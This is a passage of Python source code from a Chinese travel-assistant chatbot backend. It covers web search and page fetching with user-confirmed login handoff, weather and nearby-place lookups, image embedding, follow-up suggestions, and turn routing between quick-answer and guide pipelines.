        return deadline is not None and _time.monotonic() >= deadline

    # 阶段 1：搜索
    results: list[dict] = []
    seen_urls: set[str] = set()
    for i, q in enumerate(queries):
        _cancel_check(cid)  # 停止按钮：搜索前检查
        if _late():
            break
        _progress(cid, f"正在搜索：{q}")
        if i > 0:
            await asyncio.sleep(5)  # 拉开间隔降低限流概率（限流时有 360 兜底）
        try:
            from app import observability as obs

            with obs.span("web_search", input_data=q) as _s:
                found = await browser.search_web(q, top_n=6)
                if _s is not None:
                    _s.update(output={"results": len(found)})
        except Exception:  # noqa: BLE001
            found = []
        for r in found:
            if r["url"] not in seen_urls:
                seen_urls.add(r["url"])
                results.append(r)

    if not results:
        return []

    # 阶段 2：抓取
    sources: list[dict] = out if out is not None else []
    confirm_state = {"asks": 0, "skip_domains": set()}
    for r in results[:max_fetch]:
        _cancel_check(cid)  # 停止按钮：每个来源抓取前检查
        if _late():
            break
        try:
            from app import observability as obs

            with obs.span("open_page", input_data=r["url"]) as _s:
                page = await browser.open_page(r["url"])
                if _s is not None:
                    _s.update(output={"status": page.status, "chars": len(page.text or "")})
        except Exception:  # noqa: BLE001
            continue
        if page.status == "need_user_handoff":
            # 需登录来源：弹确认卡让用户决定，选「否」/超时才跳过（Phase 7）
            page = await _confirm_login_source(cid, browser, r, page, confirm_state, user_id)
            if page is None:
                continue
        if page.status != "ok" or len(page.text) < 400:
            continue
        if not _is_relevant(pref.destination, page.title, page.text):
            _progress(cid, f"跳过无关来源：{(page.title or r['title'])[:24]}")
            continue
        # Phase 103：全文落库，sources 只带摘录 + page_id。多轮复用时可按本轮关键词从
        # 全文重新取窗口，而不是永远复用第一轮那 1500 字（此前 page.text 抓完即弃）。
        # 存库失败返回 None，此时行为与改造前完全一致。
        from app.agent.source_pages import save_page

        page_id = save_page(cid, page.url, page.title or r["title"], page.text)
        src = {
            "title": page.title or r["title"], "url": page.url,
            "summary": _excerpt(page.text),
        }
        if page_id:
            src["page_id"] = page_id
        sources.append(src)
        _progress(cid, f"已读取：{(page.title or r['title'])[:28]}")
    return sources


MAX_CONFIRM_ASKS_PER_TURN = 2  # 每轮最多弹几次登录确认卡（防打扰）


async def _confirm_login_source(cid: str, browser, r: dict, page, state: dict, user_id: str = ""):
    """需登录来源的确认交互：问用户是否登录，选「登录」走接管，否则跳过。

    state: {"asks": int, "skip_domains": set} —— 同域名每轮只问一次，
    最多问 MAX_CONFIRM_ASKS_PER_TURN 次，超出保持旧行为（静默跳过）。
    返回登录后重新读取的 PageResult，跳过时返回 None。
    """
    from urllib.parse import urlparse

    title = (r.get("title") or "")[:30]
    domain = urlparse(page.url or r["url"]).netloc.lower()
    if settings.is_headless_server and page.page_type == "captcha":
        # 滑块/拖动类验证码：截图直播是只读的，云端浏览器无法远程拖动，
        # 弹确认卡也没意义（用户选了登录也操作不了），直接说明原因跳过
        _progress(cid, f"「{title or domain}」弹出了滑块验证码，云端浏览器无法远程操作，已跳过")
        state["skip_domains"].add(domain)
        return None
    if domain in state["skip_domains"] or state["asks"] >= MAX_CONFIRM_ASKS_PER_TURN:
        _progress(cid, f"跳过需登录的来源：{title[:24]}")
        return None

    state["asks"] += 1
    confirm_id = ask_confirm(
        cid,
        f"来源「{title or domain}」需要登录才能读取。要登录后读取吗？"
        f"（{settings.confirm_wait_s} 秒内未选择将跳过）",
        source={"title": title, "url": r["url"], "domain": domain},
    )
    choice = await wait_confirm(cid, confirm_id)
    if choice != "login":
        state["skip_domains"].add(domain)
        _progress(cid, f"已跳过需登录的来源：{title or domain}")
        return None

    # 登录接管（复用 Phase 5 组件：扫码 tab + 截图直播 + 轮询等待）
    remote = settings.is_headless_server
    await site_router._try_switch_to_qr(browser)
    shot = handoff_screenshot_path(cid)
    if remote:
        await site_router._capture(browser, shot)
    _progress(
        cid,
        f"好的，请完成 {domain} 的登录，我会自动继续读取该来源。"
        + ("（可扫描下方登录页里的二维码）" if remote else "（请在弹出的 Chrome 窗口中操作）"),
        meta={"handoff": {
            "site": "web", "site_name": domain,
            "url": page.url or r["url"],
            "mode": "remote" if remote else "local",
            "screenshot": remote,
        }},
    )
    target = SiteTarget(site="web", name=domain, url=r["url"])
    try:
        page2 = await site_router._wait_for_login(
            target, browser, lambda *a, **k: None,
            screenshot_path=shot if remote else None, user_id=user_id,
        )
    finally:
        if remote:
            try:
                import os

                os.remove(shot)
            except OSError:
                pass
    if page2 is None:
        state["skip_domains"].add(domain)
        _progress(cid, f"登录等待超时，已跳过 {domain}")
        return None
    _progress(cid, f"登录成功，继续读取：{title or domain}")
    return page2


TRAVEL_KEYWORDS = (
    "旅游", "攻略", "景点", "美食", "游玩", "打卡", "行程", "住宿", "酒店",
    "自由行", "自助游", "游记", "一日游", "必去", "必吃", "路线", "交通", "地铁",
)


def _is_relevant(destination: str, title: str, text: str) -> bool:
    """来源相关性：标题/正文需含目的地名或旅行关键词，挡住黄金价格/软件教程等噪声。"""
    from app.agent.site_router import split_cities

    hay = f"{title}\n{text[:2000]}"
    # 多城目的地任一城命中即算相关（整串比对永远不中，见 _dest_in_page 的注释）
    if any(c and c in hay for c in split_cities(destination)):
        return True
    return any(k in hay for k in TRAVEL_KEYWORDS)


def _dest_in_page(destination: str, title: str, text: str) -> bool:
    """严格版相关性（站点直抓用）：标题/正文必须出现目的地城市名。

    多城目的地（「吉隆坡、仙本那、亚庇」）按**任一城市命中**算相关。
    2026-08-01 线上事故：这里原来拿整串做子串匹配，而携程页面永远只讲一个城市，
    于是每次都判不相关，还把文案写成「页面内容异常（可能被风控拦截）」——
    携程其实抓得好好的，是我们自己把它判死了，用户以为被风控。
    """
    from app.agent.site_router import split_cities

    hay = f"{title}\n{text[:3000]}"
    cities = split_cities(destination) or [(destination or "").strip().removesuffix("市")]
    return any(c and c in hay for c in cities)


DIRECT_SYSTEM = (
    "你是 17同游 旅行助手。直接、简洁地回答用户的旅行问题，用 Markdown，"
    "篇幅与问题匹配（小问题不要长篇大论）。结合「关于用户的长期记忆」与最近对话上下文。"
    "如果答案涉及时效性信息（价格、房态、班次、政策细节、新开的店）而本轮没有提供 <web_results>，"
    "给常识参考，并提示「打开输入框旁的『联网搜索』开关再问，可以查最新信息」。不确定的事不要编造。"
    "你不能调用任何工具，绝不要输出工具调用/函数调用格式（tool_call、invoke 等），直接写回答。"
    "提供了 <web_results> 时，以搜索结果为准回答，提到具体店名、地址、价格等信息时在句末标注来源序号如 [1]；"
    "结果里没有的信息不要编，如实说搜到的有限。"
) + EXTERNAL_POLICY + HEALTH_POLICY + CURRENT_REQUEST_POLICY


_WEATHER_RE = re.compile(r"天气|气温|温度|下雨|下雪|降温|冷不冷|热不热|冷吗|热吗|穿什么|带什么衣服|穿多少")


class _WeatherCity(BaseModel):
    city: str = ""


def _live_weather_block(cid: str, user_text: str, context: str) -> str:
    """直答问天气时，先查高德实时预报，免得模型凭记忆报天气。查不到返回空串，照常直答。"""
    if not _WEATHER_RE.search(user_text or ""):
        return ""
    try:
        from app.tools.amap import build_amap_source, enabled

        if not enabled():
            return ""
        r = get_llm().classify(
            f"{context[-600:]}\n\n用户问题：{user_text}"[:1200], _WeatherCity,
            system="提取用户想查天气的城市或地区名（问题里没说就用上文正在聊的目的地），"
                   "只输出地名；确实无法判断就输出空字符串。",
            effort="off", timeout=settings.llm_route_timeout_s, retries=1,
        )
        city = (r.city or "").strip()
        if not city:
            return ""
        _progress(cid, f"正在查询{city}的实时天气…")
        source = asyncio.run(build_amap_source(city))
        line = next((ln for ln in (source or {}).get("summary", "").splitlines()
                     if ln.startswith("未来天气预报")), "")
        if not line:
            return ""
        return (f"<live_weather source=\"高德地图\" city=\"{city}\">\n{line}\n</live_weather>\n"
                "回答天气时以上面的实时预报为准，注明是高德预报；用户没问的行程不要展开。")
    except Exception:  # noqa: BLE001 — 查不到天气不该影响直答
        logger.warning("live weather lookup failed cid=%s", cid, exc_info=True)
        return ""


# 本轮打开了「联网搜索」开关的会话（2026-10-16）。按 cid 记在进程内而不是层层传参：
# 闲聊分支在 LangGraph 的 parse 节点里，开关要穿过图状态才能到那儿。
_WEB_SEARCH_CIDS: set[str] = set()
# 本轮设备定位（cid → "lng,lat" WGS-84）。只活在这一轮里，不进库、不进记忆。
_TURN_LOCATION: dict[str, str] = {}


class _NearbyKeyword(BaseModel):
    keyword: str = ""


def _nearby_block(cid: str, user_text: str) -> tuple[str, list[dict], str]:
    """用户带了定位：告诉模型他在哪，并按距离查一批周边地点 → (prompt 块, 地点卡候选, 城市)。

    解决的是「你在合肥哪个区？」这种反问——App 本来就知道。定位只在这一轮用，
    明确标成临时位置，免得被记忆提炼当成常驻城市。查不到/出错返回空，照常直答。
    """
    location = _TURN_LOCATION.get(cid, "")
    if not location:
        return "", [], ""
    try:
        from app.tools import amap

        here = _run_coro(amap.locate_device(location))
        if not here:
            return "", [], ""
        lines = [f"用户此刻所在位置（设备定位，只是临时位置，不代表常驻地，不要记进长期记忆）：{here['address']}。",
                 "用户说「附近/周边/离我近」时以这里为准，不要再反问他在哪个城市、哪个区。"]
        r = get_llm().classify(
            f"用户问题：{user_text}"[:600], _NearbyKeyword,
            system="用户在找附近的地方。输出一个适合在地图里搜索的品类或名称关键词（例：「洗浴」「火锅」「咖啡」「地铁站」），"
                   "只输出关键词本身；问题不是在找附近的地点就输出空字符串。",
            effort="off", timeout=settings.llm_route_timeout_s, retries=1,
        )
        keyword = (r.keyword or "").strip()[:20]
        cards: list[dict] = []
        if keyword:
            _progress(cid, f"正在按你的位置找附近的{keyword}")
            found = _run_coro(amap.search_around(here["location"], keyword))
            rows = []
            for i, poi in enumerate(found, 1):
                dist = f"{poi['distance']} 米" if poi["distance"] < 1000 else f"{poi['distance'] / 1000:.1f} 公里"
                rows.append(f"{i}. {poi['name']}｜{dist}｜{poi['address']}" + (f"｜评分 {poi['rating']}" if poi["rating"] else ""))
                cards.append({"name": poi["name"], "poi_name": poi["name"], "address": poi["address"],
                              "location": poi["location"],
                              "photo": f"/travel/api/img?u={_urlquote(poi['photo'], safe='')}" if poi["photo"] else ""})
            if rows:
                lines.append(f"高德地图按距离查到的附近「{keyword}」（距离为直线距离）：\n" + "\n".join(rows)
                             + "\n推荐时优先从这份清单里选，写出距离；清单里没有的不要编造距离。")
        return "\n".join(lines), cards, here["city"]
    except Exception as e:  # noqa: BLE001 — 定位是增强项，失败照常直答
        from app.agent.cancel import TurnCancelled
        from app.llm.retry import LLMUnavailableError

        if isinstance(e, (TurnCancelled, LLMUnavailableError)):
            raise
        logger.warning("nearby lookup failed cid=%s", cid, exc_info=True)
        return "", [], ""


class _SearchQueries(BaseModel):
    queries: list[str] = []


def _run_coro(coro):
    """在同步代码里跑协程：当前线程已有事件循环（图节点里）时换个线程跑。"""
    try:
        asyncio.get_running_loop()
    except RuntimeError:
        return asyncio.run(coro)
    import concurrent.futures

    with concurrent.futures.ThreadPoolExecutor(1) as pool:
        return pool.submit(asyncio.run, coro).result()


def _web_search_block(cid: str, user_text: str, context: str) -> tuple[str, list[dict]]:
    """「联网搜索」开关打开时：按上下文写查询词 → 阿里云联网搜索 → (prompt 块, 来源列表)。

    不需要搜（寒暄等）、没搜到或出错都返回 ("", [])，照常直答。
    """
    from app.agent.cancel import check as _cancel_check
    from app.agent.context_security import wrap_external
    from app.tools import web_search_api

    if not web_search_api.enabled():
        return "", []
    try:
        r = get_llm().classify(
            f"{context[-1200:]}\n\n用户最新问题：{user_text}"[:2000], _SearchQueries,
            system="根据对话上下文和用户最新问题，写 1-2 条搜索引擎查询词，必须带上地点和具体对象"
                   "（例：「合肥 洗浴中心 新开 口碑」），不要写成句子。寒暄、致谢等不需要查资料的，输出空列表。",
            effort="off", timeout=settings.llm_route_timeout_s, retries=1,
        )
        queries = [q.strip() for q in r.queries if q and q.strip()][:2]
        if not queries:
            return "", []
        _cancel_check(cid)
        _progress(cid, "正在联网搜索：" + "；".join(queries)[:48])

        async def _all():
            return await asyncio.gather(*(web_search_api.search(q, top_k=6) for q in queries))

        batches = _run_coro(_all())
        _cancel_check(cid)
        results: list[dict] = []
        seen: set[str] = set()
        for rank in range(max((len(b) for b in batches), default=0)):  # 各查询轮流取
            for batch in batches:
                if rank < len(batch) and batch[rank]["url"] not in seen and len(results) < 8:
                    seen.add(batch[rank]["url"])
                    results.append(batch[rank])
        if not results:
            _progress(cid, "联网没有搜到相关结果，按已有知识回答")
            return "", []
        parts = []
        for i, it in enumerate(results, 1):
            head = f"[{i}] {it['title']}" + (f"（{it['published']}）" if it.get("published") else "")
            parts.append(wrap_external(f"{head}\n{it['content'][:900]}", source="web_search",
                                       url=it["url"], title=it["title"]))
        block = ("<web_results>\n" + "\n".join(parts) + "\n</web_results>\n"
                 "以上是刚刚联网搜索的结果（序号即来源编号），据此回答。")
        return block, [{"title": it["title"] or it["url"], "url": it["url"],
                       **{k: it[k] for k in ("provider", "content_provider", "retrieved_at", "published", "authority", "rerank_score")
                          if k in it}} for it in results]
    except Exception as e:  # noqa: BLE001 — 搜不到不该让直答失败
        from app.agent.cancel import TurnCancelled
        from app.llm.retry import LLMUnavailableError

        if isinstance(e, (TurnCancelled, LLMUnavailableError)):
            raise
        logger.warning("direct web search failed cid=%s", cid, exc_info=True)
        return "", []


class _PhotoPlaces(BaseModel):
    city: str = ""
    places: list[str] = []


_DIRECT_IMG_TIMEOUT_S = 6.0
_DIRECT_IMG_CONCURRENCY = 4  # 同 poster：高德 key 的 QPS 配额低


def _direct_image_block(cid: str, user_text: str, context: str, web_block: str = "") -> tuple[dict, str, list[dict]]:
    """直答配实景图（2026-11-10）：挑出本轮会具体提到的地点 → 高德实景图 → (图名→代理URL, prompt 块)。

    只在「用户明确要图」或「本轮联网搜到了结果」时跑；其余直答不增加延迟。
    图只来自高德（/api/img 白名单内）——搜索结果网页里的图域名任意，不能进代理。
    查不到/出错返回 ({}, "") 或一句「没找到图」的说明，绝不让直答失败。
    """
    asked = wants_image_refresh(user_text)
    if not settings.direct_images_enabled or not (asked or web_block):
        return {}, "", []
    not_found = ("（用户想看图片，但这次没有找到可用的实景图：如实说暂时没找到这几处的图，"
                 "可以建议到大众点评/小红书看网友实拍；不要说自己是纯文字助手或不能发图。）") if asked else ""
    try:
        from app.agent.cancel import check as _cancel_check
        from app.tools import amap

        if not amap.enabled():
            return {}, "", []
        r = get_llm().classify(
            f"{context[-3000:]}\n\n{web_block[:4000]}\n\n用户最新问题：{user_text}"[:8000], _PhotoPlaces,
            system="从对话上下文和搜索结果里，挑出本轮回答最可能具体提到、用户会想看实景图的地点"
                   "（店铺/景点/酒店/餐厅的**具体名称**），最多 6 个，并给出它们所在的城市。"
                   "只取原文里出现过的具体名称，不要编造，不要泛称（如「洗浴中心」「市中心」）。"
                   "用户在要图片时，取他指的那几处；没指明就取上一轮回答里推荐的那几处。"
                   "没有合适的地点就输出空列表。" + EXTERNAL_POLICY,
            effort="off", timeout=settings.llm_route_timeout_s, retries=1,
        )
        city = (r.city or "").strip()[:20]
        places: list[str] = []
        for name in r.places:
            name = re.sub(r"[\[\]()（）!|\n]", " ", str(name or "")).strip()[:30]  # 名称要进占位符与 Markdown
            if len(name) >= 2 and name not in places:
                places.append(name)
        places = places[:6]
        if not places:
            return {}, not_found, []
        _cancel_check(cid)
        _progress(cid, "正在找实景图：" + "、".join(places)[:40])
        per_place = 3 if asked else 1

        async def _all():
            import httpx

            sem = asyncio.Semaphore(_DIRECT_IMG_CONCURRENCY)
            async with httpx.AsyncClient(trust_env=False) as client:
                async def one(name: str):
                    async with sem:
                        return await amap.search_poi_photos(client, name, city=city, limit=per_place)

                return await asyncio.wait_for(
                    asyncio.gather(*(one(n) for n in places), return_exceptions=True),
                    timeout=_DIRECT_IMG_TIMEOUT_S,
                )

        found = _run_coro(_all())
        _cancel_check(cid)
        image_map: dict[str, str] = {}
        seen_urls: set[str] = set()
        cards: list[dict] = []
        for name, info in zip(places, found):
            if not isinstance(info, dict):
                continue
            first = next(iter(info.get("photos") or []), "")
            cards.append({
                "name": name, "poi_name": info.get("name") or name,
                "address": info.get("address") or "", "location": info.get("location") or "",
                "photo": f"/travel/api/img?u={_urlquote(first, safe='')}" if first else "",
            })
            n = 0
            for url in info.get("photos") or []:
                if url in seen_urls or len(image_map) >= 10:
                    continue
                seen_urls.add(url)
                n += 1
                image_map[name if n == 1 else f"{name} 图{n}"] = f"/travel/api/img?u={_urlquote(url, safe='')}"
        if not image_map:
            return {}, not_found, cards
        block = (
            "可插入的实景图（来自高德地图的商户/网友上传图）：" + "、".join(image_map) + "\n"
            "在提到对应地点的那段后面，另起一行用 [[img:名称]] 插入，名称必须与上面完全一致，不要写网址，"
            "不要放进表格或括号里。"
            + ("用户这轮就是来要图片的：把清单里的图都放出来，每处配一句看点，并说明图来自高德、"
               "实际环境以到店为准。" if asked else "每处最多插一张。")
            + "清单里没有的地点如实说暂时没找到图；不要说自己是纯文字助手或不能发图。"
        )
        return image_map, block, cards
    except Exception as e:  # noqa: BLE001 — 配图是增强项，失败照常直答
        from app.agent.cancel import TurnCancelled
        from app.llm.retry import LLMUnavailableError

        if isinstance(e, (TurnCancelled, LLMUnavailableError)):
            raise
        logger.warning("direct image lookup failed cid=%s", cid, exc_info=True)
        return {}, not_found, []


_SUGGEST_RE = re.compile(r"\[\[\s*追问\s*[:：]([^\]\n]*)\]\]?")
_SUGGEST_DIRECTIVE = (
    "（回答写完后，另起一行用 [[追问:选项一|选项二|选项三]] 给出 2-3 个用户最可能接着发给你的短句，"
    "站在用户口吻、每个不超过 12 个字、彼此不同（例：[[追问:我在滨湖区|想带吃饭的|看看图片]]）；"
    "你在回答里向用户提了问题时，选项就是这个问题最常见的几种回答。寒暄、致谢等没有合适追问的就不写这一行。"
    "这一行不算正文，不要在正文里提到它。）"
)


def _split_suggestions(text: str) -> tuple[str, list[str]]:
    """把模型写在末尾的 [[追问:…]] 从正文里拿出来 → (正文, 追问列表)。

    追问是界面上的可点按钮，不是正文；模型没写、写歪了都只是没有按钮，正文不受影响。
    """
    found: list[str] = []
    for m in _SUGGEST_RE.finditer(text or ""):
        for item in re.split(r"[|｜]", m.group(1)):
            item = re.sub(r"[\[\]*`#>]", "", item).strip(" 　\"“”「」")
            if 1 < len(item) <= 16 and item not in found:
                found.append(item)
    body = re.sub(r"\[\[\s*追问[^\]]*$", "", _SUGGEST_RE.sub("", text or ""))  # 被截断的半截也不留
    return body.rstrip(), found[:3]


def _hide_suggestion_tail(text: str) -> str:
    """流式中：去掉已写完的追问行，以及末尾还没闭合的那半截，避免按钮文案在正文里闪一下。"""
    text = _SUGGEST_RE.sub("", text or "")
    cut = text.rfind("[[", max(0, len(text) - 60))
    if cut >= 0 and "]]" not in text[cut:] and "追问"[: len(text) - cut - 2] == text[cut + 2: cut + 4]:
        text = text[:cut]
    elif text.endswith("["):
        text = text[:-1]
    return text.rstrip()


def _place_cards(cards: list[dict], answer: str, asked: bool) -> list[dict]:
    """回答里真的提到了的地点 → 地点卡（名称/地址/图/导航）。没坐标的不出卡（卡的用处就是导航和加入行程）。"""
    from app.agent.nav_links import build_nav_links

    out: list[dict] = []
    for c in cards:
        if not c.get("location") or not (asked or c["name"] in answer or c["poi_name"] in answer):
            continue
        nav = build_nav_links(c["location"], c["poi_name"])
        if not nav:
            continue
        out.append({"name": c["poi_name"], "address": c["address"], "photo": c["photo"],
                    "location": c["location"], "nav": nav})
    return out[:6]


def run_direct_answer(cid: str, user_text: str, user_id: str) -> None:
    """轻量直答（Phase 22）：无浏览器、无来源，记忆+近几轮历史 → 单次流式生成。

    适用：常识/建议/追问/闲聊类问题。复用流式占位消息机制，支持停止；回复后照常提炼记忆。
    """
    import time as _time

    from app.agent.cancel import TurnCancelled, is_cancelled

    llm = get_llm()
    mem_ctx = gather_context(cid, "", user_id, user_text=user_text)  # 无目的地：只注入三元组记忆
    # Phase 31：标准角色结构（system + 真实交替历史 + user），记忆/摘要带标签
    history_msgs, summary = _assemble_history(cid, current_user_text=user_text)  # Phase 34 全文历史
    # 批5：直答里问酒店/交通实时价格也要守可信度纪律（无日期标参考价、先追问）
    # Phase 58 KV 友好：每轮会变的 directive 末置到 user，system 保持静态吃 DeepSeek 前缀缓存
    from app.agent.realtime_guard import credibility_directive

    user_parts: list[str] = []
    if summary:
        user_parts.append(f"<conversation_summary>\n{summary}\n</conversation_summary>")
    if mem_ctx["block"]:
        user_parts.append(f"<background_memory>\n{mem_ctx['block']}\n</background_memory>")
    # 「那边冷不冷」这类直答同样需要跨会话指代消解（2026-07-31）
    recent_plan = _recent_plan_prefix(cid, user_id).strip()
    if recent_plan:
        user_parts.append(recent_plan)
    directive = credibility_directive(user_text)
    if directive:
        user_parts.append(directive.strip())
    weather = _live_weather_block(cid, user_text, "\n".join(user_parts))
    if weather:
        user_parts.append(weather)
    nearby_block, nearby_cards, here_city = _nearby_block(cid, user_text)
    if nearby_block:
        user_parts.append(nearby_block)
    web_sources: list[dict] = []
    web_block = ""
    if cid in _WEB_SEARCH_CIDS:
        recent = "\n".join(str(m.get("content", ""))[:400] for m in history_msgs[-4:])
        if here_city:
            recent += f"\n（用户当前在{here_city}）"
        web_block, web_sources = _web_search_block(cid, user_text, recent)
        if web_block:
            user_parts.append(web_block)
        # 开关已经开着：别再叫用户「打开联网搜索」（线上实测模型照着 system 提示照说不误）
        user_parts.append("（本轮已开启联网搜索，不要再提示用户打开「联网搜索」开关；搜索结果没覆盖的"
                          "价格、团购、营业状态，建议用户到大众点评/美团等平台核实。）")
    # 直答配实景图：要图时地点在上一轮回答里，所以上下文要比搜索那步给得长
    image_map, image_block, place_cards = _direct_image_block(
        cid, user_text, "\n".join(str(m.get("content", ""))[:1500] for m in history_msgs[-4:]), web_block)
    if image_block:
        user_parts.append(image_block)
    known = {c["poi_name"] for c in place_cards}
    place_cards = place_cards + [c for c in nearby_cards if c["poi_name"] not in known]
    user_parts.append(f"用户问题：{user_text}")
    if settings.direct_suggestions_enabled:
        user_parts.append(_SUGGEST_DIRECTIVE)
    messages = (
        [{"role": "system", "content": DIRECT_SYSTEM}]
        + history_msgs
        + [{"role": "user", "content": "\n\n".join(user_parts)}]
    )

    msg_id = _add_streaming_message(cid)
    content_parts: list[str] = []
    reasoning_parts: list[str] = []
    last_flush = _time.monotonic()
    truncated = False
    for kind, delta in llm.stream_generate_with_reasoning(
        # Phase 44 快思考：用快模型（无长推理链，真正秒回）；MODEL_DIRECT 可在 .env 覆盖
        # P0：max_tokens 2000→4000（2000≈1500字，长攻略写到酒店就被截断）
        messages=messages, model=settings.model_direct or settings.model_classifier, max_tokens=4000,
        cid=cid,  # cid：重试退避期间也响应停止
        effort=settings.direct_reasoning_effort,  # 2026-10-15：直答默认低档思考，首字更快
    ):
        if kind == "finish":
            truncated = delta == "length"  # 触到 max_tokens = 被截断
            continue
        (reasoning_parts if kind == "reasoning" else content_parts).append(delta)
        if is_cancelled(cid):
            partial = _hide_suggestion_tail("".join(content_parts))
            if image_map and partial:  # 停止时也别把占位符原样留给用户
                partial = _embed_images(partial, image_map, streaming=True)
            _finalize_streaming_message(
                msg_id, (partial + "\n\n_（已停止生成）_") if partial else "已停止本轮。",
                "".join(reasoning_parts), meta={},
            )
            raise TurnCancelled()
        if _time.monotonic() - last_flush > settings.streaming_flush_interval_s:
            shown = _hide_suggestion_tail(_strip_toolcall_leak("".join(content_parts)))
            if image_map:
                shown = _embed_images(shown, image_map, streaming=True)
            _update_streaming_message(msg_id, shown, "".join(reasoning_parts))
            last_flush = _time.monotonic()
    raw_answer = "".join(content_parts)
    answer, suggestions = _split_suggestions(_strip_toolcall_leak(raw_answer))
    if image_map and answer.strip():
        answer = _embed_images(answer, image_map)  # 占位符→图；模型漏插时在醒目提及处兜底
    if raw_answer.strip() and not answer.strip():
        suggestions = []
        # 模型把整段回答写成了工具调用（以为自己能搜）→ 不把这种文本给用户
        logger.warning("direct answer was tool-call markup cid=%s", cid)
        answer = ("这个问题需要查最新信息。打开输入框旁的「联网搜索」开关，再发一次就能联网查。"
                  if cid not in _WEB_SEARCH_CIDS else "这次没能整理出回答，请再发一次。")
    if truncated and answer:  # P0：不静默截断——明确告知并给完整版路径
        answer += ("\n\n---\n> ⚠️ 这是快速回答，内容较长已截断。要**完整攻略**（含全程路线、"
                   "每天酒店、分项预算、注意事项），请打开输入框旁的「深度推理」开关重新提问。")
    saved = extract_and_save(cid, user_text, answer, user_id)  # 有依赖：saved 要进 meta
    direct_meta = {"memories_used": mem_ctx.get("used", []), "memories_saved": saved}
    if web_sources:  # direct=True：带来源但不是攻略，前端不出预算/海报等攻略按钮
        direct_meta.update(sources=web_sources, direct=True)
    if mem_ctx.get("announced"):  # 已通知过的记忆变更，下一轮据此跳过
        direct_meta["memories_changed"] = mem_ctx["announced"]
    if suggestions and not truncated:
        direct_meta["suggestions"] = suggestions      # 前端渲染成可点的追问按钮
    cards = _place_cards(place_cards, answer, wants_image_refresh(user_text)) if answer else []
    if cards:
        direct_meta["places"] = cards                 # 地点卡：图 / 导航 / 加入行程
    _finalize_streaming_message(
        msg_id, answer or "抱歉，这次没有生成内容，请重试。", "".join(reasoning_parts),
        meta=direct_meta,
    )
    update_history_summary(cid)  # Phase 103：同 finalize_guide，压缩不挡终稿


def run_conversation_turn(
    cid: str, user_text: str, user_id: str, turn_id: str = "", deep_reasoning: bool = False,
    sandbox_enabled: bool = False, image_ids: list[str] | None = None, web_search: bool = False,
    location: str = "",
) -> None:
    """BackgroundTasks 入口：三路路由（Phase 22/23）→ 各链路。

    direct=轻量直答（无浏览器）；guide=LangGraph 攻略流水线（checkpoint/反思）；
    research=deepagents 深度研究（**仅经用户「深度推理」开关进入**；开关关但判为复杂
    问题时走 guide 并弹建议提示）。路由失败一律 guide。
    """
    from app import observability as obs
    from app.agent.cancel import TurnCancelled, clear_cancel
    from app.agent.deep_research import resolve_route, run_deep_research
    from app.agent.graph import run_guide_graph
    from app.llm.client import get_llm

    from app.llm.retry import LLMUnavailableError, clear_down

    clear_down(cid)  # 上一轮的「模型不可用」标记不带进新一轮：用户重试时要真的再试
    if web_search:
        _WEB_SEARCH_CIDS.add(cid)
    else:
        _WEB_SEARCH_CIDS.discard(cid)
    if location:
        _TURN_LOCATION[cid] = location
    else:
        _TURN_LOCATION.pop(cid, None)
    _mark_inflight(cid, turn_id, user_id)
    # Phase 105：带图消息。**图先变成文本，再走现有路由**——刻意不给路由新增一条
    # 「图片链路」，也不换成开放式 agent（那个我们已经有了，就是 Phase 21 的
    # deep_research，而它的教训写在 CLAUDE.md 里：弱模型会挥霍浏览器超时，只能靠
    # system_prompt 里的硬性资源纪律硬压）。固定流水线换来的可预测/可观测/可停止/
    # checkpoint 续跑/部分收成，是 Phase 14/16/101/102 一路攒出来的，不该为「更开放」丢掉。
    # 真正放开的是**输入端**：意图现在可能藏在图里，先把图翻译成结构化线索喂给现有路由。
    if image_ids:
        try:
            from app.agent import vision
            from app.agent.context_security import wrap_external

            _progress(cid, f"正在看你发的 {len(image_ids)} 张图…")
            reading = vision.describe_user_images(
                image_ids, cid=cid, on_note=lambda t: _progress(cid, t))
            if reading.text:
                # 用户上传的图，内容本身仍是**外部的**（可能是别人的聊天截图、网页截图），
                # 必须走与网页正文同一条防线。
                user_text = (user_text + "\n\n" if user_text else "") + wrap_external(
                    reading.text, source="user_image", title="用户上传的图片")
            # Phase 112：读图说明是**我们自己的话**，必须留在 wrap_external 之外——
            # 混进去审计时就分不清哪句是模型「看」出来的、哪句是我们说的。
            # 它也必须真的进 prompt：模型不知道自己看的是一张缩糊了的图，就会把
            # 缩糊了的价格和日期当成看清楚了的。
            if reading.note:
                user_text = (user_text + "\n\n" if user_text else "") + reading.note
            if reading.any_unread:
                _image_unreadable(cid, total=reading.total, ok=reading.ok)
        except Exception:  # noqa: BLE001 — 看不了图不该让整轮失败
            logger.warning("user image analysis failed cid=%s", cid, exc_info=True)
            _image_unreadable(cid)
    try:
        # Langfuse turn trace（Phase 24）：本轮所有 LLM 调用/工具 span 都嵌套在其下
        with obs.turn_trace(
            cid=cid, user_id=user_id, input_text=user_text,
            metadata={"turn_id": turn_id, "deep_reasoning": deep_reasoning, "web_search": web_search},
        ) as _trace:
            # 澄清延续护栏（Phase 59.1）：上一条助手消息是澄清式短问句（如「玩几天呢？」）时，
            # 本轮用户消息（如「10天」）是规划流程的**延续**，必须回 guide 走完整采集——
            # 三路分类器只看本条文本，「10天」孤立看会被误判成 direct 快答（踩坑：
            # 四城行程答完天数后凭参数知识空写攻略，无小红书/高德/搜索来源）。
            if _is_clarify_continuation(cid):
                route, suggest_deep = "guide", False
            else:
                route, suggest_deep = resolve_route(user_text, get_llm(), deep_reasoning)
            if _trace is not None:
                try:  # v4 span 只有 update；路由结果记在根 span metadata 上
                    _trace.update(metadata={"route": route, "suggest_deep": suggest_deep})
                except Exception:  # noqa: BLE001
                    pass
            if suggest_deep:
                # 带 meta 的 progress 终稿后不被 clear_plain_progress 清掉，提示常驻本轮。
                # hint_prompt 存原问题，前端「一键深度重生成」直接复用，不用重打（批2）
                _progress(
                    cid,
                    ("已用快速模式作答。" if web_search else "已用快速模式作答（未联网检索）。")
                    + "想要联网抓取真实来源、配图和完整"
                    "攻略/研究报告，点下方按钮用深度模式重新回答（约 2-6 分钟）。",
                    meta={"hint": "deep_reasoning", "hint_prompt": user_text},
                )
            if route == "research":
                asyncio.run(run_deep_research(cid, user_text, user_id, sandbox_enabled))
            elif route == "direct":
                run_direct_answer(cid, user_text, user_id)
            else:
                asyncio.run(run_guide_graph(cid, user_text, user_id, turn_id))
    except TurnCancelled:
        _ensure_stopped_message(cid)  # 用户主动停止：已生成部分已终稿，无终稿则补一条
    except Exception as e:  # noqa: BLE001
        if _caused_by(e, LLMUnavailableError):
